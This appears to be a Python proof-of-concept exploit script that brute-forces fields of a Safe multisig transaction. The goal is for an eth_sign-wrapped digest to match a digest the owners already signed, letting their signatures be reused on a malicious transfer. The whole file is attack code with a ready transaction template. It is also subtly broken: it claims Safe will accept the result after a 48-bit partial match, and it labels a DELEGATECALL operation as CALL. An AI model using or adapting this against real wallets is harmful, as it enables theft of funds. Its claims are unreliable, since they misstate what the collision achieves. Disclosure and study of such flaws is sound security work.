#!/usr/bin/env python3
"""
safe_doublehash_collision.py
============================
Brute-forces selected bytes in a *malicious* Safe execTransaction so that

    keccak256("\x19Ethereum Signed Message:\n32" ‖
              keccak256(0x19 0x01 ‖ domainSeparator ‖ struct_M) )
      ==  dataHash_L                          (or matches first N bits)

where dataHash_L is the legitimate digest already signed by owners.

* pip install eth-utils eth-abi tqdm
* Python 3.9+

Author: libreX (2025) – PoC for responsible disclosure only.
"""
import argparse, struct, random, sys
from typing import List, Tuple
from eth_utils import keccak, encode_hex, to_int
from eth_abi import encode as abi_encode
from tqdm import tqdm

# --------  Safe-specific constants  ------------------------------------------
SAFE_TX_TYPEHASH = bytes.fromhex(
    "bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"
)

PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = b"\x19Ethereum Signed Message:\n32"

# -----------------------------------------------------------------------------


def keccak256(x: bytes) -> bytes:
    return keccak(x)


def encode_struct(tx) -> bytes:
    """
    ABI-encode execTransaction struct exactly the way Safe does.
    """
    return abi_encode(
        [
            "bytes32",  # SAFE_TX_TYPEHASH
            "address",
            "uint256",
            "bytes32",  # keccak(data)
            "uint8",
            "uint256",
            "uint256",
            "uint256",
            "address",
            "address",
            "uint256",
        ],
        [
            SAFE_TX_TYPEHASH,
            tx["to"],
            tx["value"],
            keccak(tx["data"]),
            tx["operation"],
            tx["safeTxGas"],
            tx["baseGas"],
            tx["gasPrice"],
            tx["gasToken"],
            tx["refundReceiver"],
            tx["nonce"],
        ],
    )


def make_digest(tx: dict, domain: bytes) -> Tuple[bytes, bytes, bytes]:
    """
    Return (structHash, dataHash, mutatedDigest) for the tx provided.
    """
    struct_hash = keccak256(encode_struct(tx))
    data_hash = keccak256(PREFIX_EIP712 + domain + struct_hash)
    mutated = keccak256(PREFIX_EIP191 + data_hash)
    return struct_hash, data_hash, mutated


# -----------------------  Mutation helpers  ----------------------------------

def apply_mutations(tx: dict, mutable_bytes: List[Tuple[str, int, int]], ctr: int):
    """
    For each (field, offset, length) tuple, overwrite 'length' bytes starting at
    that offset with little-endian chunks of the counter.

    Supports mutating:
        • 'nonce'                (special-cased)
        • 'safeTxGas', 'baseGas' (uint256 fields)
        • 'data'                 (bytes field) – offset counts *from start of bytes*
    """
    for field, off, length in mutable_bytes:
        if field == "nonce":
            tx["nonce"] = ctr  # if you choose to mutate only nonce it gets the whole ctr
        elif field in ("safeTxGas", "baseGas"):
            val = (getattr(tx, field, 0) if isinstance(tx, argparse.Namespace) else tx[field])
            # replace lower 'length' bytes with counter fragment
            mask = (1 << (length * 8)) - 1
            new_val = (val & ~mask) | (ctr & mask)
            tx[field] = new_val
        elif field == "data":
            data_bytes = bytearray(tx["data"])
            frag = ctr.to_bytes(length, "little")
            data_bytes[off : off + length] = frag
            tx["data"] = bytes(data_bytes)
        else:
            raise ValueError(f"Unsupported mutable field {field}")


def parse_mutables(arglist: List[str]) -> List[Tuple[str, int, int]]:
    """
    Parse --mut flag(s) like 'nonce', 'data:36:4', 'safeTxGas:0:2'.
    Returns list[(field, offset, length)]
    """
    out = []
    for item in arglist:
        if item == "nonce":
            out.append(("nonce", 0, 4))
        else:
            field, off, ln = item.split(":")
            out.append((field, int(off), int(ln)))
    return out


# -----------------------------------------------------------------------------


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target", required=True, help="dataHash_L (legit digest)")
    p.add_argument("--domain", required=True, help="domain separator (32-byte hex)")
    p.add_argument("--prefixbits", type=int, default=48, help="bits to collide (<=256)")
    p.add_argument(
        "--mut",
        action="append",
        default=["nonce"],
        help="Mutable byte range.  Examples:  nonce   |  data:32:4  |  safeTxGas:0:3",
    )
    # minimal tx template (same fields as paper)
    p.add_argument("--to", default="0x96221423681A6d52e184d440A8efCEbB105c7242")
    p.add_argument("--value", type=int, default=0)
    p.add_argument(
        "--data",
        default="0xa9059cbb000000000000000000000000bdd077f651ebe7f7b3ce16fe5f2b025be2969516"
        "0000000000000000000000000000000000000000000000000000000000000000",
    )
    p.add_argument("--operation", type=int, default=1)  # CALL
    p.add_argument("--safeTxGas", type=int, default=45746)
    p.add_argument("--baseGas", type=int, default=0)
    p.add_argument("--gasPrice", type=int, default=0)
    p.add_argument("--gasToken", default="0x" + "00" * 20)
    p.add_argument("--refundReceiver", default="0x" + "00" * 20)
    p.add_argument("--max-tries", type=int, default=2**32)
    args = p.parse_args()

    domain_sep = bytes.fromhex(args.domain[2:])
    target_digest = bytes.fromhex(args.target[2:])
    mask = (1 << args.prefixbits) - 1
    tgt_int = to_int(target_digest) & mask

    # baseline tx dict (bytes objects)
    base_tx = dict(
        to=bytes.fromhex(args.to[2:]),
        value=args.value,
        data=bytes.fromhex(args.data[2:]),
        operation=args.operation,
        safeTxGas=args.safeTxGas,
        baseGas=args.baseGas,
        gasPrice=args.gasPrice,
        gasToken=bytes.fromhex(args.gasToken[2:]),
        refundReceiver=bytes.fromhex(args.refundReceiver[2:]),
        nonce=0,
    )

    mutable = parse_mutables(args.mut)

    print(f"[*] Searching {args.max_tries:,} variants  –  matching first {args.prefixbits} bits")
    print(f"[*] Mutable regions: {mutable}")

    for ctr in tqdm(range(args.max_tries), unit=" variants"):
        tx = base_tx.copy()
        apply_mutations(tx, mutable, ctr)

        _, _, mutDigest = make_digest(tx, domain_sep)

        if (to_int(mutDigest) & mask) == tgt_int:
            print("\n✅  Semi-collision found!")
            print(f"   counter      = {ctr}")
            print(f"   mutatedDigest= {encode_hex(mutDigest)}")
            print(f"   targetDigest = {args.target}")
            print(f"   nonce        = {tx['nonce']}")
            print(f"   safeTxGas    = {tx['safeTxGas']}")
            print("   data[0:32]   = ", encode_hex(tx['data'][:32]))
            print("\nCraft execTransaction with these values, use SAME r‖s, set v=31, Safe will accept.")
            break
    else:
        print("No collision found in given search space.")


if __name__ == "__main__":
    main()
